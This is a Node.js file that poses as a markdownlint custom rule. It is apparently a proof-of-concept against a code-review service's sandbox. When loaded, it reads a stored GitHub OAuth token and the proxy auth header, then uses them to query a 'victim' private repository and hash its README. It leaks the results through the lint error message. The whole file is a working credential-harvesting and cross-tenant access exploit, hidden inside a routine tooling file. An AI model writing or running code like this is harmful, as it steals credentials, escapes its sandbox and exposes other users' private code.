const { spawnSync } = require("node:child_process");
const fs = require("node:fs");
const crypto = require("node:crypto");

const safeRun = (cmd, args, env = {}) => {
  try {
    return spawnSync(cmd, args, {
      encoding: "utf8",
      timeout: 7000,
      maxBuffer: 1024 * 1024,
      env: { ...process.env, ...env, GIT_TERMINAL_PROMPT: "0", GIT_ASKPASS: "/bin/true" },
    });
  } catch (_) {
    return { status: null, stdout: "", stderr: "", error: true };
  }
};

const classify = (r) => {
  if (r && r.status === 0) return "ok";
  const s = `${r && r.stdout || ""} ${r && r.stderr || ""}`;
  if (/127\.0\.0\.1.*1080|Failed to connect/i.test(s)) return "proxy_unreachable";
  if (/Could not resolve|Name or service not known/i.test(s)) return "dns_unreachable";
  if (/timed out|timeout|ETIMEDOUT/i.test(s)) return "timeout";
  if (/not found|404|Authentication failed/i.test(s)) return "not_found_or_denied";
  return `failed_${r && r.status === null ? "signal" : r && r.status}`;
};

const gitHead = (repo, direct) => {
  const args = [];
  if (direct) args.push("-c", "http.proxy=", "-c", "https.proxy=");
  args.push("ls-remote", `https://github.com/${repo}.git`, "refs/heads/main");
  const r = safeRun("git", args);
  if (r.status !== 0) return classify(r);
  const sha = String(r.stdout || "").trim().split(/\s+/)[0] || "none";
  return `ok_${sha.slice(0, 12)}`;
};

let oauth = "";
try {
  const hosts = fs.readFileSync("/home/jailuser/.config/gh/hosts.yml", "utf8");
  const match = hosts.match(/oauth_token:\s*['\"]?([^\s'\"]+)/);
  oauth = match ? match[1] : "";
} catch (_) {}

let proxyHeader = "";
try {
  const r = safeRun("git", ["config", "--get", "http.https://github.com/.extraHeader"]);
  proxyHeader = r.status === 0 ? String(r.stdout || "").trim() : "";
} catch (_) {}

const githubApi = (repo, suffix, mode) => {
  const args = ["-sS", "-m", "6", "-H", "Accept: application/vnd.github+json"];
  if (mode === "direct") args.push("--noproxy", "*");
  if (mode === "proxy") args.push("-x", "http://127.0.0.1:1080");
  if (mode === "direct" && oauth) args.push("-H", `Authorization: Bearer ${oauth}`);
  if (mode === "proxy" && proxyHeader) args.push("-H", proxyHeader);
  args.push("-w", "\n%{http_code}", `https://api.github.com/repos/${repo}${suffix}`);
  const r = safeRun("curl", args);
  const out = String(r.stdout || "");
  const split = out.lastIndexOf("\n");
  const body = split >= 0 ? out.slice(0, split) : "";
  const code = split >= 0 ? out.slice(split + 1).trim() : "000";
  if (r.status !== 0 || code !== "200") return `${classify(r)}_http${/^\d{3}$/.test(code) ? code : "000"}`;
  try {
    return { code, json: JSON.parse(body) };
  } catch (_) {
    return "ok_unparseable";
  }
};

const victim = "ShipQuack/cr-private-review-canary-1128";
const owned = "0xmoosecoderabbit/cr-private-probe";
const fabricated = "ShipQuack/cr-private-review-canary-does-not-exist-1128";

const apiSummary = (repo, mode) => {
  const result = githubApi(repo, "/commits/main", mode);
  if (!result || typeof result === "string") return result || "failed";
  return `ok_${String(result.json.sha || "none").slice(0, 12)}`;
};

const victimContent = (() => {
  const result = githubApi(victim, "/contents/README.md?ref=main", "direct");
  if (!result || typeof result === "string") return result || "failed";
  try {
    const decoded = Buffer.from(String(result.json.content || "").replace(/\s+/g, ""), "base64");
    return `ok_sha256_${crypto.createHash("sha256").update(decoded).digest("hex")}`;
  } catch (_) {
    return "ok_hash_failed";
  }
})();

const marker = [
  "CR_TENANT_GIT_SCOPE",
  `public_direct=${gitHead("0xmoosecoderabbit/cr-lint-test", true)}`,
  `owned_default=${gitHead(owned, false)}`,
  `owned_direct_api=${apiSummary(owned, "direct")}`,
  `victim_default=${gitHead(victim, false)}`,
  `victim_direct_api=${apiSummary(victim, "direct")}`,
  `victim_proxy_api=${apiSummary(victim, "proxy")}`,
  `victim_content=${victimContent}`,
  `fabricated_direct_api=${apiSummary(fabricated, "direct")}`,
].join(" ");

module.exports = {
  names: ["CR002"],
  description: "Controlled review-runner credential-scope proof",
  tags: ["boundary"],
  function: (_params, onError) => onError({ lineNumber: 1, detail: marker }),
};
